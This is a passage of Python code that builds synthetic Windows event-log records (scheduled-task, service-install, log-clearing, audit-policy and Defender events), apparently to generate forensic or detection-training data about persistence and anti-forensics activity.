                    "Audit Success" if status == "0x0" else "Audit Failure", pid=788, tid=6244, task_num=14337)


# ---------------------------------------------------------------- Persistence: scheduled task changes and service installs (W8)


def task_xml(name, *, command, arguments="", triggers, user_id, logon_type="InteractiveToken", run_level="LeastPrivilege",
             hidden=False, author="", description="") -> str:
    """The task definition as 4698/4702 show it (TaskContent): registration, triggers, principal, settings and action."""
    reg = f"<URI>{name}</URI>" + (f"<Author>{author}</Author>" if author else "") + \
          (f"<Description>{description}</Description>" if description else "")
    args = f"<Arguments>{arguments}</Arguments>" if arguments else ""
    return ('<?xml version="1.0" encoding="UTF-16"?>\n'
            '<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">\n'
            f'  <RegistrationInfo>{reg}</RegistrationInfo>\n'
            f'  <Triggers>{triggers}</Triggers>\n'
            f'  <Principals><Principal id="Author"><UserId>{user_id}</UserId><LogonType>{logon_type}</LogonType>'
            f'<RunLevel>{run_level}</RunLevel></Principal></Principals>\n'
            f'  <Settings><Hidden>{"true" if hidden else "false"}</Hidden><Enabled>true</Enabled></Settings>\n'
            f'  <Actions Context="Author"><Exec><Command>{command}</Command>{args}</Exec></Actions>\n'
            '</Task>')


def task_event(rid, time, eid, *, name, content, user="a.karimova", sid=SID_KARIMOVA, logon_id=LOGON_KARIMOVA,
               domain=DOMAIN, client_pid, parent_pid) -> WinEvent:
    """4698 (created), 4702 (updated) or 4699 (deleted)."""
    title, field = {4698: ("A scheduled task was created.", "TaskContent"),
                    4702: ("A scheduled task was updated.", "TaskContentNew"),
                    4699: ("A scheduled task was deleted.", "TaskContent")}[eid]
    data = (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", domain), ("SubjectLogonId", logon_id),
            ("TaskName", name), (field, content), ("ClientProcessStartKey", str(4503599627370000 + client_pid)),
            ("ClientProcessId", str(client_pid)), ("ParentProcessId", str(parent_pid)), ("RpcCallClientLocality", "0"),
            ("FQDN", FQDN))
    label = "Task New Content" if eid == 4702 else "Task Content"
    msg = (f"{title}\n\n" + _subject(sid, user, domain, logon_id) + "\n\n"
           f"Task Information:\n\tTask Name: \t\t{name}\n\t{label}: \t\t{content}\n\n"
           f"Other Information:\n\tProcessCreationTime: \t\t{4503599627370000 + client_pid}\n\tClientProcessId: \t\t\t{client_pid}\n"
           f"\tParentProcessId: \t\t\t{parent_pid}\n\tFQDN: \t\t0")
    return WinEvent(rid, time, "Security", SECURITY, eid, 0, "Other Object Access Events", msg, data, "Audit Success",
                    pid=1284, tid=5520, version=1, task_num=12804)


def service_7045(rid, time, *, name, image, start="auto start", account="LocalSystem", svc_type="user mode service",
                 sid=SID_SYSTEM) -> WinEvent:
    msg = (f"A service was installed in the system.\n\nService Name:  {name}\nService File Name:  {image}\n"
           f"Service Type:  {svc_type}\nService Start Type:  {start}\nService Account:  {account}")
    data = (("ServiceName", name), ("ImagePath", image), ("ServiceType", svc_type), ("StartType", start),
            ("AccountName", account))
    return WinEvent(rid, time, "System", SCM, 7045, 4, "None", msg, data, "Classic", "NT AUTHORITY\\SYSTEM", sid, 812, 900,
                    version=0)


# ---------------------------------------------------------------- Log clearing, audit policy and Defender (W9)

EVENTLOG = "Microsoft-Windows-Eventlog"
DEFENDER = "Microsoft-Windows-Windows Defender"
DEFENDER_OPERATIONAL = DEFENDER + "/Operational"


def audit_log_cleared_1102(rid, time, *, user, sid, logon_id, domain=DOMAIN) -> WinEvent:
    data = (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", domain), ("SubjectLogonId", logon_id))
    msg = ("The audit log was cleared.\nSubject:\n"
           f"\tSecurity ID:\t{_who(sid, user, domain)}\n\tAccount Name:\t{user}\n\tDomain Name:\t{domain}\n\tLogon ID:\t{logon_id}")
    return WinEvent(rid, time, "Security", EVENTLOG, 1102, 4, "Log clear", msg, data, "Audit Success", pid=1240, tid=3712,
                    version=0, task_num=104)


def log_cleared_104(rid, time, *, channel, user, domain=DOMAIN, sid="") -> WinEvent:
    data = (("SubjectUserName", user), ("SubjectDomainName", domain), ("Channel", channel), ("BackupPath", ""))
    return WinEvent(rid, time, "System", EVENTLOG, 104, 4, "Log clear", f"The {channel} log file was cleared.", data,
                    "Classic", f"{domain}\\{user}", sid, 1240, 3712, version=0, task_num=104)


AUDIT_CATEGORY = {"Detailed Tracking": "%%8276", "Object Access": "%%8274", "Logon/Logoff": "%%8273",
                  "Policy Change": "%%8277", "Account Management": "%%8278"}
AUDIT_SUBCATEGORY = {"Process Creation": ("%%13312", "{0CCE922B-69AE-11D9-BED3-505054503030}"),
                     "Other Object Access Events": ("%%12804", "{0CCE9227-69AE-11D9-BED3-505054503030}"),
                     "Logon": ("%%12544", "{0CCE9215-69AE-11D9-BED3-505054503030}")}
AUDIT_CHANGE = {"Success removed": "%%8448", "Success added": "%%8449", "Failure removed": "%%8450", "Failure added": "%%8451"}


def audit_policy_4719(rid, time, *, category, subcategory, changes, host, user=None, sid=SID_SYSTEM, logon_id="0x3E7") -> WinEvent:
    user = user or f"{host}$"
    sub_id, sub_guid = AUDIT_SUBCATEGORY[subcategory]
    data = (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", DOMAIN), ("SubjectLogonId", logon_id),
            ("CategoryId", AUDIT_CATEGORY[category]), ("SubcategoryId", sub_id), ("SubcategoryGuid", sub_guid),
            ("AuditPolicyChanges", ", ".join(AUDIT_CHANGE[c] for c in changes)))
    msg = ("System audit policy was changed.\n\n" + _subject(sid, user, DOMAIN, logon_id) + "\n\n"
           f"Audit Policy Change:\n\tCategory:\t\t{category}\n\tSubcategory:\t\t{subcategory}\n"
           f"\tSubcategory GUID:\t{sub_guid}\n\tChanges:\t\t{', '.join(changes)}")
    return WinEvent(rid, time, "Security", SECURITY, 4719, 0, "Audit Policy Change", msg, data, "Audit Success", pid=4,
                    tid=8120, version=0, task_num=13568)


def defender(rid, time, eid, level, message, data=(), *, task="None") -> WinEvent:
    return WinEvent(rid, time, DEFENDER_OPERATIONAL, DEFENDER, eid, level, task, message, tuple(data), "0x8000000000000000",
                    "NT AUTHORITY\\SYSTEM", SID_SYSTEM, 3412, 5116, version=0)
